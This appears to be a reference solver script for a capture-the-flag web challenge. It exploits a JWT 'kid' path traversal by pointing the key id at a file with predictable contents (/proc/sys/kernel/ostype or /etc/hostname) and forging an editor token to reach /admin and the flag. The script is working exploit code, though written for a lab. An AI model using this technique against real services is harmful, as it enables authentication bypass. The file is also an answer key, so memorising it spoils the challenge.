#!/usr/bin/env python3
"""
Reference solver -- "astaga berKIDding" (keyring, internal notes)

The Editor's Desk picks its verification key with `KEYS_DIR + "/" + kid` and
never normalises or containment-checks `kid`. Pointing `kid` at a file whose
contents are public and fixed turns signature verification into "sign it
yourself":

  1. POST /login        -> a free reader pass; a name, no account, no password
  2. GET  /admin        -> 403, and the debug panel names the `kid` it looked up
  3. re-sign that pass with role=editor and kid=../../proc/sys/kernel/ostype
     (the server reads that file, mode 444, contents "Linux\\n", and uses those
      bytes as the signing key -- and we can read the same bytes)
  4. GET  /admin        -> 200 + flag

Pure standard library.

    python3 solver/solve.py
    python3 solver/solve.py --url http://target:5000
    python3 solver/solve.py --kid ../../etc/hostname --key 'keyring-prod-01\\n'
"""

from __future__ import annotations

import argparse
import sys

from jwtkit import (
    BOLD,
    DEFAULT_HOSTNAME,
    DIM,
    EDITOR_CLAIMS,
    GREEN,
    RED,
    RESET,
    body_json,
    candidate_keys,
    decode_token,
    extract_flag,
    forge,
    http,
    parse_key,
    reader_pass,
)


def main() -> int:
    parser = argparse.ArgumentParser(description="keyring reference solver (JWT kid path traversal)")
    parser.add_argument("--url", default="http://localhost:5000", help="target base URL")
    parser.add_argument("--name", default="reader", help="name written in the subscribers' register")
    parser.add_argument(
        "--hostname",
        default=DEFAULT_HOSTNAME,
        help="container hostname, i.e. the contents of /etc/hostname",
    )
    parser.add_argument("--kid", help="force one specific kid instead of the known-content list")
    parser.add_argument("--key", help="key for --kid (escape sequences honoured, e.g. $'Linux\\n')")
    args = parser.parse_args()

    base = args.url.rstrip("/")
    print(f"{BOLD}[*] target:{RESET} {base}")

    # 1. A free reader pass. Nothing to guess: no account, no password.
    status, token, text = reader_pass(base, args.name)
    if status != 200 or not token:
        print(f"{RED}[-] could not claim a pass (HTTP {status}): {text.strip()}{RESET}")
        return 1
    header, payload = decode_token(token)
    print(
        f"{GREEN}[1]{RESET} POST /login -> pass role={payload.get('role')} kid={header.get('kid')}"
    )

    # 2. The desk refuses, and says which kid it looked up and why.
    status, text = http(f"{base}/admin", token=token)
    debug = body_json(text).get("debug", {})
    print(
        f"{DIM}[2]{RESET} GET /admin as reader -> {status} "
        f"(kid={debug.get('kid')!r}, {debug.get('reason')})"
    )

    # 3. Re-sign that pass as an editor, using a file we can predict.
    if args.kid:
        candidates = [(args.kid, parse_key(args.key or ""))]
    else:
        candidates = list(candidate_keys(args.hostname))

    for kid, key in candidates:
        status, text = http(f"{base}/admin", token=forge(EDITOR_CLAIMS, kid, key))
        print(f"{DIM}[3]{RESET} kid={kid!r} key={key.decode(errors='replace')!r} -> {status}")

        # 4. Flag.
        if status == 200:
            flag = extract_flag(text)
            if not flag:
                print(f"{RED}[-] HTTP 200 but no flag in the body{RESET}")
                return 1
            print(f"{GREEN}{BOLD}[+] FLAG: {flag}{RESET}")
            return 0

    print(f"{RED}[-] no candidate key produced an editor pass{RESET}")
    return 1


if __name__ == "__main__":
    sys.exit(main())
